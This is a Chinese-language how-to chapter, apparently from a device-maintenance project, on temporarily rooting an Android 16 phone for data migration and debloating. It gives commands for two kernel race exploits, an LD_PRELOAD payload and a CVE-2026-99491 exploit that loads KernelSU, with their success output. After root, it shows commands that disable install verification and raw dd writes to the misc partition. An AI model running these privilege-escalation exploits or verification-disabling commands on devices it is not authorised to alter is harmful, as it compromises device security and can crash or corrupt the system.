# 04 · 临时 Root

> 目标：拿到一个足够做数据迁移/去膨胀的 root shell。**不需要永久 root。**
> 本项目验证过两条路线，按内核版本二选一。

## 1. 路线选择

| 内核 | 方案 | 说明 |
|---|---|---|
| `6.12.58-android16-6-g…-ab15213644-4k` | **preload 型**（LD_PRELOAD 竞态） | 命中率约 1/2，失败会 panic 重启 |
| `6.12.69-android16-6-g…-ab16372235-4k` | **CVE-2026-99491 + KernelSU LKM** | 第 2 轮通常成功，拿到 `u:r:ksu:s0` |

```powershell
adb shell uname -r    # 先确认内核
```

## 2. 路线 A：preload 型

```bash
# 推送 payload
adb push preload.so /data/local/tmp/preload.so
adb shell "chmod 755 /data/local/tmp/preload.so"

# 执行（会打印 slide/pselect 过程）
adb shell "timeout 90 sh -c 'LD_PRELOAD=/data/local/tmp/preload.so id'"
```

成功标志：

```
[+] direct credential result uid=0 euid=0 gid=0
[+] embedded su wrote ... to /data/local/tmp/su
[+] direct-root-summary root=1 id=1 su=1/2 daemon=…
uid=0(root) … context=u:r:kernel:s0
```

之后可用 `/data/local/tmp/su -c '<cmd>'`。

**注意**：`u:r:kernel:s0` + SELinux 被设成 permissive，能写块设备，但对某些 app 目录仍受 SELinux 限制。

## 3. 路线 B：CVE-2026-99491 + KernelSU

```bash
adb push exp profile.json ko-syms.txt kernelsu.ko ksud /data/local/tmp/cve99491/
adb install -r -g KernelSU.apk          # 管理器必须在，exp 会从它取资源
adb shell "cd /data/local/tmp/cve99491 && ./exp --ksu --syms ./ko-syms.txt"
```

成功标志：

```
[ksu] module live, userspace failures=0 enforce=1
[+] ksu ready
adb shell su -c id → uid=0(root) … context=u:r:ksu:s0
```

**坑 1（必踩）**：`PARKED: this boot already holds an anchor; reboot before another run`
→ 每轮尝试之间**必须重启**。所以重试逻辑是「重启 → 等待 boot_completed → 跑 exp → 查 su」，见 `scripts/22-root-retry.ps1`。

**坑 2**：`ERR=symbols_missing:1 ksys_unshare`
→ `ko-syms.txt` 缺符号。从官方 GKI `System.map` 里把 `ksys_unshare` 的地址补进去。

**坑 3**：exp 与内核版本必须匹配 `profile.json` 里的 release 字符串，否则失败或 panic。

## 4. 拿到 root 后立刻做的事

```bash
# 1) 关保安装校验，方便后续 adb 装 APK
su -c 'settings put global verifier_verify_adb_installs 0'
su -c 'settings put global package_verifier_enable 0'
su -c 'settings put secure install_non_market_apps 1'

# 2) 插电常亮（避免 /sdcard 掉线）
su -c 'settings put global stay_on_while_plugged_in 7'

# 3) 确认能读写块设备（需要时）
su -c 'ls -l /dev/block/by-name/ | head'
```

## 5. 进入稳定 fastboot / fastbootd 的两种办法

```bash
# A. 写 misc（需要 root）：下一次开机进 fastboot
su -c 'dd if=/dev/zero of=/dev/block/by-name/misc bs=1024 count=2'
su -c 'printf boot-fastboot | dd of=/dev/block/by-name/misc bs=1 conv=notrunc'
su -c '/system/bin/reboot'

# B. 从系统进 fastbootd（不需要 root，最稳）
adb shell reboot fastboot
# 之后 fastboot getvar is-userspace  → yes
```

## 6. 清理（用完 root 之后）

```bash
# 卸载 KernelSU 模块与自身
su -c 'ksud uninstall'
# 或只卸载内核模块
su -c 'ksud unload'
# 删掉临时 payload
adb shell "rm -rf /data/local/tmp/cve99491 /data/local/tmp/preload.so"
```

## 7. 风险声明

两条路线都是**内核竞态利用**，失败表现为 panic 重启（数据不丢，但会中断正在进行的操作）。
**不要在关键操作（刷机、恢复）进行中执行 root 尝试。**
